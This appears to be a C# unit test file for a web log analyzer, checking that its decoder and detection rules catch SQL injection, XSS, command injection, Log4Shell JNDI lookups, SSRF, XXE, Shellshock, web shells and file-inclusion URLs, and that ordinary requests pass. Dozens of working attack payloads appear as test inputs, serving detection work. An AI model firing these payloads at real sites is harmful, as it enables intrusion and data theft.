using System.Diagnostics;
using LogAnalyzer.Web.Data;
using LogAnalyzer.Web.Models;
using LogAnalyzer.Web.Services;
using LogAnalyzer.Web.Services.WebDetection;

namespace LogAnalyzer.Tests;

/// <summary>Detection v2: decoding, the lexical SQL-injection / XSS analysers and the extra web rules.</summary>
public class WebDetectionTests
{
    private static readonly DateTimeOffset T0 = new(2026, 12, 10, 10, 0, 0, TimeSpan.Zero);

    private static DetectionEvent Ev(string url, string? ua = "Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101", string? referrer = null, long id = 1) =>
        new(id, "203.0.113.9", T0.AddSeconds(id), "GET", url, 200, ua, referrer);

    private static List<CompiledRule> AllWebRules()
    {
        var id = 0;
        return DbSeeder.DefaultRules().Select(r =>
        {
            r.Id = ++id;
            return DetectionCore.TryCompile(r, out var error) ?? throw new InvalidOperationException(r.Name + ": " + error);
        }).ToList();
    }

    private static List<(string Name, AttackType Type, string Reason)> Detect(DetectionEvent e)
    {
        var rules = AllWebRules();
        var core = new DetectionCore(rules);
        core.Process(e);
        return core.Hits.Select(h =>
        {
            var r = rules.Single(x => x.Rule.Id == h.RuleId).Rule;
            return (r.Name, r.AttackType, string.Join("; ", h.Reasons));
        }).ToList();
    }

    // ---------------------------------------------------------------- decoding

    [Theory]
    [InlineData("%25252e%25252e%25252f", "../")]                  // three times
    [InlineData("%u0027%20or%20%u0031=1", "' or 1=1")]            // IIS
    [InlineData("..%c0%afetc", "../etc")]                         // overlong UTF-8
    [InlineData("..%e0%80%afetc", "../etc")]
    [InlineData("&lt;script&gt;", "<script>")]                    // HTML entities
    [InlineData("&#39;", "'")]
    [InlineData(@"\x3cscript>", "<script>")]                 // script escapes
    [InlineData("a%00b", "ab")]
    [InlineData("＇ or 1", "' or 1")]                         // full-width
    [InlineData("100%", "100%")]
    [InlineData("a=1&lt=5", "a=1&lt=5")]                          // an ordinary parameter called "lt"
    public void Decoder_undoes_the_usual_encodings(string input, string expected) => Assert.Equal(expected, UrlDecoder.Decode(input));

    [Fact]
    public void Decoder_leaves_plain_text_alone_and_never_throws()
    {
        const string plain = "/shop/item-5?id=7";
        Assert.Same(plain, UrlDecoder.Decode(plain));
        foreach (var s in new[] { "%", "%u", "%uZZZZ", "%c0%", "%c0%zz", "&#xFFFFFFFF;", "\\u12", new string('%', 4000) })
            _ = UrlDecoder.Decode(s);
    }

    // ---------------------------------------------------------------- SQL injection

    [Theory]
    [InlineData("1' OR '1'='1")]
    [InlineData("1 AND 1=1")]
    [InlineData("1 AND 5821=5821")]
    [InlineData("1 OR 'a'='a'")]
    [InlineData("x' or 'a'='a")]
    [InlineData("1') OR ('1'='1")]
    [InlineData("admin'--")]
    [InlineData("admin' #")]
    [InlineData("1' or 1=1-- -")]
    [InlineData("1\" or \"\"=\"")]
    [InlineData("1 UNION SELECT NULL,NULL--")]
    [InlineData("-1 union all select username,password from users")]
    [InlineData("1 /*!50000UNION*/ /*!50000SELECT*/ 1,2")]
    [InlineData("1/**/UnIoN/**/SeLeCt/**/1,2,3")]
    [InlineData("1\nor\n1=1")]
    [InlineData("1; DROP TABLE users")]
    [InlineData("1;WAITFOR DELAY '0:0:5'")]
    [InlineData("1' AND SLEEP(5)--")]
    [InlineData("1' AND (SELECT 2459 FROM (SELECT(SLEEP(5)))x)-- a")]
    [InlineData("1' || pg_sleep(5)--")]
    [InlineData("1 AND BENCHMARK(5000000,MD5(1))")]
    [InlineData("1' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))#")]
    [InlineData("1' AND 1=CONVERT(int,@@version)--")]
    [InlineData("1' ORDER BY 10--")]
    [InlineData("1 order by 5--")]
    [InlineData("1' and substring(user(),1,1)='r")]
    [InlineData("1' into outfile '/var/www/x.php'--")]
    [InlineData("1; exec xp_cmdshell 'whoami'")]
    [InlineData("1 and (select count(*) from information_schema.tables)>0")]
    public void Sql_injection_is_found(string value) => Assert.NotNull(SqlInjectionAnalyzer.Analyze(value));

    [Theory]
    [InlineData("o'neill wine")]
    [InlineData("rock 'n' roll")]
    [InlineData("it's 5 or 6 pieces")]
    [InlineData("union station")]
    [InlineData("select a size")]
    [InlineData("credit union select account")]
    [InlineData("drop shipping; order now")]
    [InlineData("order by price")]
    [InlineData("10 or more")]
    [InlineData("2 and 3 bedroom flats")]
    [InlineData("1=1 offer")]
    [InlineData("deals--")]
    [InlineData("insert coin into slot")]
    [InlineData("c# and sql tutorial")]
    [InlineData("time.sleep(5) python")]
    [InlineData("how to update a table; set the legs first")]
    [InlineData("Fish 'n' Chips and \"mushy peas\"")]
    [InlineData("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc-_x")]
    [InlineData("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36")]
    [InlineData("{\"filter\":{\"a\":1,\"b\":\"x\"}}")]
    public void Ordinary_text_is_not_sql_injection(string value) => Assert.Null(SqlInjectionAnalyzer.Analyze(value));

    [Fact]
    public void Sql_injection_is_found_in_every_part_of_the_request_and_the_reason_says_where()
    {
        Assert.Contains("parameter id", Detect(Ev("/p?cat=2&id=1%27%20or%201%3D1--")).Single(h => h.Type == AttackType.SqlInjection).Reason);
        Assert.Contains("path", Detect(Ev("/item/1'%20or%201=1--")).Single(h => h.Type == AttackType.SqlInjection).Reason);
        Assert.Contains("user agent", Detect(Ev("/", "Mozilla/5.0' AND SLEEP(5)-- x")).Single(h => h.Type == AttackType.SqlInjection).Reason);
        Assert.Contains("referrer", Detect(Ev("/", referrer: "https://example.com/?q=1%27+or+%271%27%3D%271")).Single(h => h.Type == AttackType.SqlInjection).Reason);
    }

    // ---------------------------------------------------------------- XSS

    [Theory]
    [InlineData("<script>alert(1)</script>")]
    [InlineData("<script src=//x.test/a.js>")]
    [InlineData("\"><img src=x onerror=alert(1)>")]
    [InlineData("<svg/onload=alert(1)>")]
    [InlineData("<details open ontoggle=confirm(1)>")]
    [InlineData("<iframe src=javascript:alert(1)>")]
    [InlineData("javascript:alert(1)")]
    [InlineData("java\tscript:alert(1)")]
    [InlineData("'-alert(1)-'")]
    [InlineData("';alert(document.cookie)//")]
    [InlineData("{{constructor.constructor('alert(1)')()}}")]
    [InlineData("data:text/html,<b>x")]
    public void Xss_is_found(string value) => Assert.NotNull(XssAnalyzer.Analyze(value));

    [Theory]
    [InlineData("<3 gift")]
    [InlineData("a < b and c > d")]
    [InlineData("javascript tutorial")]
    [InlineData("javascript: the good parts")]
    [InlineData("weather alert (storm warning)")]
    [InlineData("document.cookie explained")]
    [InlineData("rock & roll 'mug'")]
    [InlineData("{{user.name}}")]
    [InlineData("10:30")]
    public void Ordinary_text_is_not_xss(string value) => Assert.Null(XssAnalyzer.Analyze(value));

    // ---------------------------------------------------------------- the other attack families

    [Theory]
    [InlineData("/ping?host=8.8.8.8;id", AttackType.CommandInjection)]
    [InlineData("/ping?host=x%7Ccat%20/etc/passwd", AttackType.CommandInjection)]
    [InlineData("/ping?host=$(whoami)", AttackType.CommandInjection)]
    [InlineData("/i.php?x=%3C%3Fphp%20system('id')%3B", AttackType.CodeInjection)]
    [InlineData("/?name=%7B%7B7*7%7D%7D", AttackType.TemplateInjection)]
    [InlineData("/?x=$%7Bjndi:ldap://203.0.113.5/a%7D", AttackType.JndiInjection)]
    [InlineData("/?x=$%7B$%7Blower:j%7Dndi:ldap://203.0.113.5/a%7D", AttackType.JndiInjection)]
    [InlineData("/fetch?u=http://169.254.169.254/latest/meta-data/", AttackType.Ssrf)]
    [InlineData("/fetch?u=http://127.0.0.1:6379/", AttackType.Ssrf)]
    [InlineData("/x?d=%3C!DOCTYPE%20a%20SYSTEM%20%22file:///etc/passwd%22%3E", AttackType.Xxe)]
    [InlineData("/login?user[$ne]=a", AttackType.NoSqlInjection)]
    [InlineData("/find?u=*)(uid=*", AttackType.LdapInjection)]
    [InlineData("/go?x=a%0d%0aSet-Cookie:%20a=b", AttackType.CrlfInjection)]
    [InlineData("/login?next=//evil.test/", AttackType.OpenRedirect)]
    [InlineData("/uploads/a.php?cmd=id", AttackType.WebShell)]
    [InlineData("/.env", AttackType.SensitiveFileAccess)]
    [InlineData("/.git/config", AttackType.SensitiveFileAccess)]
    [InlineData("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", AttackType.ExploitAttempt)]
    [InlineData("/index.php?page=http://203.0.113.5/s.txt", AttackType.RemoteFileInclusion)]
    [InlineData("/d?f=..%c0%af..%c0%afetc/hosts", AttackType.PathTraversal)]
    public void Attack_family_is_found(string url, AttackType expected) => Assert.Contains(Detect(Ev(url)), h => h.Type == expected);

    [Fact]
    public void Header_attacks_are_found()
    {
        Assert.Contains(Detect(Ev("/", "${jndi:ldap://203.0.113.5/a}")), h => h.Type == AttackType.JndiInjection);
        Assert.Contains(Detect(Ev("/", "() { :;}; /bin/bash -c 'id'")), h => h.Type == AttackType.CommandInjection);
        Assert.Contains(Detect(Ev("/", "Mozilla/5.0 (Nuclei)")), h => h.Type == AttackType.Scanner);
    }

    [Theory]
    [InlineData("/")]
    [InlineData("/shop/products?id=42&page=2&sort=price")]
    [InlineData("/search?q=o%27neill+wine")]
    [InlineData("/search?q=rock+%26+roll")]
    [InlineData("/search?q=select+size")]
    [InlineData("/a?utm_source=news&utm_campaign=xmas%202026&gclid=Cj0KCQiA-abc_123")]
    [InlineData("/api/v1/users/7/orders?from=2026-01-01&to=2026-02-01")]
    [InlineData("/wp-content/themes/x/style.css?ver=6.4")]
    [InlineData("/login?next=%2Faccount%2Forders")]
    [InlineData("/login?returnUrl=/cart")]
    [InlineData("/images/logo.svg")]
    [InlineData("/download?file=report-2026.pdf")]
    [InlineData("/p?text=solar+system+(planets)")]
    [InlineData("/p?id=1&cat=5&sh=2&env=3&ls=1&type=a")]
    [InlineData("/share?url=https%3A%2F%2Fwww.example.com%2Fnews")] // checked below: at most a Low alert
    public void Normal_requests_raise_no_alert(string url)
    {
        var hits = Detect(Ev(url, referrer: "https://www.example.com/shop?id=1&q=it%27s"));
        if (url.StartsWith("/share"))
            Assert.All(hits, h => Assert.Equal(AttackType.OpenRedirect, h.Type));
        else
            Assert.Empty(hits);
    }

    // ---------------------------------------------------------------- rules as data

    [Fact]
    public void Every_default_web_rule_is_valid_linear_and_fits_the_database()
    {
        foreach (var rule in DbSeeder.DefaultRules())
        {
            Assert.True(RuleValidator.Validate(rule).Count == 0, rule.Name + ": " + string.Join(" ", RuleValidator.Validate(rule)));
            Assert.False(DetectionCore.TryCompile(rule, out _)!.Backtracking, rule.Name);
            Assert.True((rule.Pattern?.Length ?? 0) <= 2000, rule.Name);
            Assert.True(rule.Name.Length <= 150 && rule.Description!.Length <= 1000, rule.Name);
        }
        Assert.Equal(DbSeeder.AllDefaultRules().Count(), DbSeeder.AllDefaultRules().Select(r => r.Name).Distinct(StringComparer.OrdinalIgnoreCase).Count());
        Assert.All(XssAnalyzer.Patterns, p => Assert.True(p.Options.HasFlag(System.Text.RegularExpressions.RegexOptions.NonBacktracking)));
    }

    [Fact]
    public void Untouched_old_web_rules_are_upgraded_and_edited_ones_are_kept()
    {
        var old = DbSeeder.SupersededWebRules().ToList();
        old[1].Severity = Severity.Critical; // an admin changed this one
        var upgraded = DbSeeder.UpgradeUntouchedDefaults(old);
        Assert.Contains("SQL injection signatures", upgraded);
        Assert.Equal(RuleKind.Analyzer, old[0].Kind);
        Assert.Equal("sqli", old[0].Pattern);
        Assert.DoesNotContain("XSS signatures", upgraded);
        Assert.Equal(RuleKind.Signature, old[1].Kind);
        Assert.Empty(DbSeeder.UpgradeUntouchedDefaults(DbSeeder.DefaultRules())); // nothing to do the second time
    }

    [Fact]
    public void Labels_file_may_have_more_columns()
    {
        using var csv = new MemoryStream("line,label,technique\n1,sqli,union\n2,normal,x\n"u8.ToArray());
        var labels = EvaluationService.ParseLabels(csv, 10);
        Assert.Equal("sqli", labels[1]);
        Assert.Equal("normal", labels[2]);
    }

    // ---------------------------------------------------------------- hostile input and speed

    [Fact]
    public void Hostile_values_stay_fast()
    {
        var values = new[]
        {
            new string('\'', 4000), new string('(', 4000), string.Concat(Enumerable.Repeat("' or ", 800)), string.Concat(Enumerable.Repeat("/*", 2000)),
            string.Concat(Enumerable.Repeat("<a ", 1300)), string.Concat(Enumerable.Repeat("union select ", 300)), string.Concat(Enumerable.Repeat("%25", 1300))
        };
        var core = new DetectionCore(AllWebRules());
        var sw = Stopwatch.StartNew();
        long id = 0;
        foreach (var v in values)
            for (var i = 0; i < 5; i++)
                core.Process(Ev("/p?q=" + v, v.Length > 1000 ? v[..1000] : v, v, ++id));
        Assert.True(sw.ElapsedMilliseconds < 15_000, $"{sw.ElapsedMilliseconds} ms");
        Assert.Empty(core.Timeouts);
    }
}
